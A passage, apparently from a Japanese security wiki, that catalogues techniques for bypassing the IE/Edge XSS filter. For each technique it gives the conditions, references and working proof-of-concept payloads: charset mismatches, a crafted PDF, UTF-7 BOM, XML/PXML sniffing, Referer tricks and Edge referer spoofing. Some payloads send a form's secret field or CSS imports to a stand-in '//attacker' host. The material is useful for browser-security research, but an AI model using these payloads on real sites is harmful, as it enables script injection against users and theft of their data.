以下のPoCで使用するx-chinese-cnsという文字コードで具体例を示す。x-chinese-cnsでは`旡`という文字が0xA13Eにマップされている。このとき、ページの文字コードとしてx-chinese-cnsが設定されたページからこの文字列を含むクエリ`<script/旡`を反射型XSSを持つパラメータにつけて送信する。すると、送信されるリクエストは、`旡`をUTF-8で表現したものではなく、x-chinese-cnsでエンコードしたバイトそのものである`</script/0xA1>` (0x3Eは`>`)となり、ページ中には`<script>`タグが書き込まれる。通常なら`<script>`タグを書けばXSSフィルターは動作するはずだが、ここでは動作しない。この理由は、フィルターは誤って`<script/旡`という文字列をみており、遮断条件`<sc{r}ipt.*?>`にマッチしなかったためであると推測される。

参考URL:
* http://masatokinugawa.l0.cm/2017/05/xss14.html

PoC:

* https://l0.cm/bypass/ie_x-chinese-cns_text.html
```html
<meta charset=utf-8>
<script>
  document.charset="x-chinese-cns";
  location="https://vulnerabledoma.in/bypass/text?q=<script/旡alert(1)<\/script/旡"
</script>
```
(属性値のみでXSSする場合) https://l0.cm/bypass/ie_x-chinese-cns_attribute.html
```html
<meta charset=utf-8>
<script>
  document.charset="x-chinese-cns";
  location="https://vulnerabledoma.in/bypass/attribute?q=乜onmouseover=alert(1)//"
</script>
```

他の文字コードでも同じように、エンコードされた文字列と実際に送信されるバイト列で不一致を起こせばバイパスできる。
* https://l0.cm/bypass/ie_hz_text.html
* https://l0.cm/bypass/ie_hz_attribute.html
* https://l0.cm/bypass/ie_iso2022jp_text.html
* https://l0.cm/bypass/ie_iso2022jp_attribute.html

(以下はシステムロケールが日本語の環境では再現するが、ドイツ語の環境では再現しなかったもの。他のベクターとは少し動作原理が異なるように思えるが、はっきりした原理はよくわからない。参考までに掲載。)
* https://l0.cm/bypass/ie_0xff_text.html
* https://l0.cm/bypass/ie_0xff_attribute.html

### Adobe Acrobat Readerプラグインの利用(IEのみ)
攻撃可能条件:
1. POSTリクエスト経由のXSSがある
2. ターゲットがAdobe Acrobat Readerプラグインを使用している

参考URL:
* http://insert-script.blogspot.com/2017/01/complete-internet-explorer-xss-filter.html

PoC:

https://l0.cm/bypass/ie_postxss_bypass.pdf
```
%PDF-1.1
1 0 obj
<<
/Type /Catalog
/Outlines 2 0 R
/Pages 3 0 R
/OpenAction 33 0 R
/AcroForm 22 0 R
>>
endobj
2 0 obj
<<
/Type /Outlines
/Count 0
>>
endobj
3 0 obj
<<
/Type /Pages
/Kids [4 0 R]
/Count 1
>>
endobj
4 0 obj
<<
/Type /Page
/Annot [ 23 0 R ]
/Parent 3 0 R
/MediaBox [0 0 612 792]
/Contents 5 0 R
/Resources <<
/ProcSet [/PDF /Text]
/Font << /F1 6 0 R >>
>>
>>
endobj
5 0 obj
<< /Length 56 >>
stream
BT /F1 12 Tf 100 700 Td 15 TL (JavaScript example) Tj ET
endstream
endobj
6 0 obj
<<
/Type /Font
/Subtype /Type1
/Name /F1
/BaseFont /Helvetica
/Encoding /MacRomanEncoding
>>
endobj

33 0 obj
<<
/S /SubmitForm
/F
        <<
        % URL TO SUBMIT TO:
        /F (https://vulnerabledoma.in/bypass/text)
        /FS /URL
        >>
% SPECIFIES THE FORMAT AND OTHER FORM RELATED CONFIGURATION
/Flags 6
>>
endobj

22 0 obj
<<
    /Fields [23 0 R]
>>
endobj
23 0 obj
<<
    /DA (/Helv 12 Tf 0 g)
    /F 4
    /FT /Tx
    /Rect [ 9.526760 680.078003 297.527008 702.078003 ]
    /Subtype /Widget
    /Type /Annot
    % PARAMETER NAME
    /T (q)
    % PARAMETER PAYLOAD
    /V (<script>alert\(1\)</script>)
    /P 4 0 R
>>
endobj
trailer
<<
/Root 1 0 R
>>
```

### XMLへのContent Sniffingの利用(IEのみ)
攻撃可能条件:
1. 任意のタグが書けるXSSがある
2. `X-Content-Type-Options:nosniff`がついていない
3. ページの先頭から文字列を記述できる

参考URL:
* https://twitter.com/0x6D6172696F/status/753647521050849280

PoC:

https://vulnerabledoma.in/bypass/text?q=%3C?xml%20version=%221.0%22?%3E%3Cx:script%20xmlns:x=%22http://www.w3.org/1999/xhtml%22%3Ealert%281%26%23x29%3B%3C/x:script%3E
```xml
<?xml version="1.0"?><x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1&#x29;</x:script>
```

### UTF-7 BOMの利用(IEのみ)
攻撃可能条件:
1. ページの先頭から文字列を記述できる
2. `+`、`/`、`-`といった記号の記述が許されている

補足:

`+/v8`、`+/v9`、`+/v+`、`+/v/`はUTF-7の[BOM](https://ja.wikipedia.org/wiki/%E3%83%90%E3%82%A4%E3%83%88%E3%82%AA%E3%83%BC%E3%83%80%E3%83%BC%E3%83%9E%E3%83%BC%E3%82%AF)として扱われる。IEでは、この文字列がページの先頭にあると、そのページの文字コードはUTF-7であるとみなされる。
ページ内に文字コードが指定されている場合でも、`history.back()`を経由して開きなおすと、そのページの文字コードはUTF-7として扱われる。(なお、後者の動作は2013年7月にMicrosoftに報告済みであるが、現在まで動作の変更は行われなかった。)

PoC:

(ページに文字コード指定がない場合) https://vulnerabledoma.in/bypass/text?q=%2B/v8-%2BADw-script%2BAD4-alert(1)%2BADw-/script%2BAD4-
```html
+/v8-+ADw-script+AD4-alert(1)+ADw-/script+AD4-
```

(ページに文字コード指定がある場合) https://l0.cm/bypass/ie_utf7.html
```html
<script>
function go(){
  window.open("https://vulnerabledoma.in/bypass/text?q=%2B/v8-%2BADw-script%2BAD4-alert(location)%2BADw-/script%2BAD4-&charset=utf-8","a");
  setTimeout(function(){window.open("https://l0.cm/h_back.html","a")},1000);
}
</script>
<button onclick=go()>go</button>
```

### `<?PXML>`の利用(IEのみ)
攻撃可能条件:
1. 反射型のXSSがある
2. 注入点までに3つ以上の`<`がでてこない
3. そのページのドキュメントモードが9以下に設定されているか、フレームに埋め込むなどで9以下のドキュメントモードを設定できる

参考URL:
* http://masatokinugawa.l0.cm/2017/05/xss13.html

PoC:

https://vulnerabledoma.in/bypass/text?q=%3C?PXML%3E%3Chtml:script%3Ealert(1)%3C/html:script%3E&xuac=9
```html
<?PXML><html:script>alert(1)</html:script>
```
https://vulnerabledoma.in/bypass/text?q=%3CPXML%3E%3Chtml:script%3Ealert(1)%3C/html:script%3E&xuac=9
```html
<PXML><html:script>alert(1)</html:script>
```

### リファラの利用

IE/EdgeのXSSフィルターは、同じドメイン(サブドメインを含む)またはlocalhostからのRefererヘッダがついているケースで、XSSフィルターを動作させない。そうしたリファラを付けることができた場合バイパスが可能となる。

#### 同じドメイン(サブドメインも含む)内にあるリンク機能の利用
攻撃可能条件:
1. 反射型のXSSがある
2. 同じドメイン(サブドメインも含む)でXSSのページへのリンクが作れる

PoC:

* https://vulnerabledoma.in/bypass/same-domain-link.html
* https://www.vulnerabledoma.in/bypass/same-domain-link.html
```html
<a href="https://vulnerabledoma.in/bypass/text?q=<script>alert(1)</script>">Click HERE</a>
```

#### 任意のURLを指定できる箇所でのバイパス
攻撃可能条件:
1. リンクで反射型のXSSが可能な箇所がある

補足:

脆弱な箇所を二重にリンクしてリファラをつけることで、`javascript:` URLへのリンクをXSSフィルターを反応させずに作成できる。

PoC:

https://vulnerabledoma.in/bypass/link?q=?q=javascript%253Aalert(1)
```html
<a href="?q=javascript%3Aalert(1)">Link</a>
```

#### 脆弱なformへの送信前の状態をページ上に維持できる場合
攻撃可能条件:
1. 反射型のXSSがある
2. 脆弱なformへの送信前の状態を同じドメイン(サブドメインも含む)のページ上に維持できる

PoC:

https://vulnerabledoma.in/bypass/form?q=%26%23x22%3B%3E%26%23x3C%3Bscript%3Ealert%26%23x28%3B1)%26%23x3C%3B/script%3E

```html
<form action="form">
<input type="hidden" name="q" value="&#x22;>&#x3C;script>alert&#x28;1)&#x3C;/script>">
<input type="hidden" name="secret" value="a09d3ef0">
<input type="submit">
</form>
```

#### optionタグの利用
攻撃可能条件:
1. 任意のタグが書けるXSSがある
2. そのXSSが既存のフォーム内にある

参考URL:
* https://html5sec.org/xssfilter/entities

PoC:

https://vulnerabledoma.in/bypass/form3?q=%3Cbutton%20formaction=form3%3ECLICK%3Cselect%20name=q%3E%3Coption%3E%26lt%3Bscript%3Ealert(1)%26lt%3B/script%3E
```html
<form action=submit>
<button formaction=form3>CLICK<select name=q><option>&lt;script>alert(1)&lt;/script>
</form>
```
#### 空のiframeの利用
攻撃可能条件:
1. 任意のタグが書けるXSSがある
2. そのページがフレームへの埋め込みを許可している

補足:

XSSで空のiframeを作り、そのフレームへスクリプトを書いたURLをナビゲーションすると、脆弱なドメイン自身のリファラがつくことによりバイパスが起こる。

参考URL:
* http://www.cracking.com.ar/bugs/2016-07-14/

PoC:

https://l0.cm/bypass/ieedge_iframe.html
```html
<!-- Found by @magicmac2000 -->
<iframe onload="contentWindow[0].location='//vulnerabledoma.in/bypass/text?q=<script>alert(location)</script>'" src="//vulnerabledoma.in/bypass/text?q=%3Ciframe%3E"></iframe>
```

#### リファラ偽装バグの利用(Edgeのみ)
攻撃可能条件: 
1. 反射型のXSSがある

参考URL:
* https://www.brokenbrowser.com/referer-spoofing-patch-bypass/

PoC:

https://l0.cm/bypass/edge_referer_spoofing.html
```html
<script>
//Found by @magicmac2000
function go(){
  var win = window.open("edge_referer_spoofing_redirector");
  var ifr = win.document.createElement("iframe");
  win.document.appendChild(ifr);
  win[0].opener = win;
  win[0].setTimeout("alert('wait');opener.location='https://vulnerabledoma.in/bypass/text?q=<script>alert(1)<\/script>'");
}
</script>
<button onclick=go()>go</button>
```

### formactionの利用(情報の取得のみ)
攻撃可能条件:
1. 反射型のXSSがある
2. 秘密情報を含む既存のフォーム内容の送信先になれる位置に新たなformaction属性を書ける

PoC:

https://vulnerabledoma.in/bypass/form?q=%22%3E%3Cbutton%20formaction=//attacker/%3E
```html
<form action="form">
<input type="hidden" name="q" value=""><button formaction=//attacker/>">
<input type="hidden" name="secret" value="a09d3ef0">
<input type="submit">
</form>
```

### styleでの文字参照化した文字列の利用(styleの記述のみ)
攻撃可能条件:
1. 反射型のXSSがある
2. CSSで攻撃可能な状況になっている
  
補足:

反応文字列の一部である`@`,`:`,`\`,`(`などの実体参照表記が考慮されていないため、実体参照表記が許されているSVG内のstyleブロックや属性値中でバイパスが起こる。
IEでは、CSSで情報を読み取る攻撃だけでなく、場合によっては`behavior:url()`を介してスクリプトの実行が可能。

参考URL:
* https://twitter.com/0x6D6172696F/status/752190911879184384
* http://www.businessinfo.co.uk/labs/talk/The_Sexy_Assassin.ppt
* https://blog.innerht.ml/cascading-style-scripting/

PoC:

https://vulnerabledoma.in/bypass/text?q=%3Csvg%3E%3Cstyle%3E%26commat%3Bimport'//attacker'%3C/style%3E
```html
<svg><style>&commat;import'//attacker'</style>
```
https://vulnerabledoma.in/bypass/text?q=%3Csvg%3E%3Cstyle%3E@%26bsol%3B0069mport%27//attacker%27%3C/style%3E
```html
<svg><style>@&bsol;0069mport'//attacker'</style>
```
(IE+IE10モードのみ) https://vulnerabledoma.in/bypass/text?q=%3Cp%20style="behavior%26colon%3Burl('/bypass/usercontent/xss.txt')"%3Etest&xuac=10
```html
<p style="behavior&colon;url('/bypass/usercontent/xss.txt')">
```
(IE+IE10モードのみ)  https://vulnerabledoma.in/bypass/text?q=%3Cp%20style="behavior:url%26lpar%3B'/bypass/usercontent/xss.txt')"%3Etest&xuac=10
```html
<p style="behavior:url&lpar;'/bypass/usercontent/xss.txt')">
```

## 過去のバイパス
[Fixed Bypass Archive](https://github.com/masatokinugawa/filterbypass/wiki/Fixed-Bypass-Archive#ieedge%E3%81%AExss%E3%83%95%E3%82%A3%E3%83%AB%E3%82%BF%E3%83%BC) にて掲載。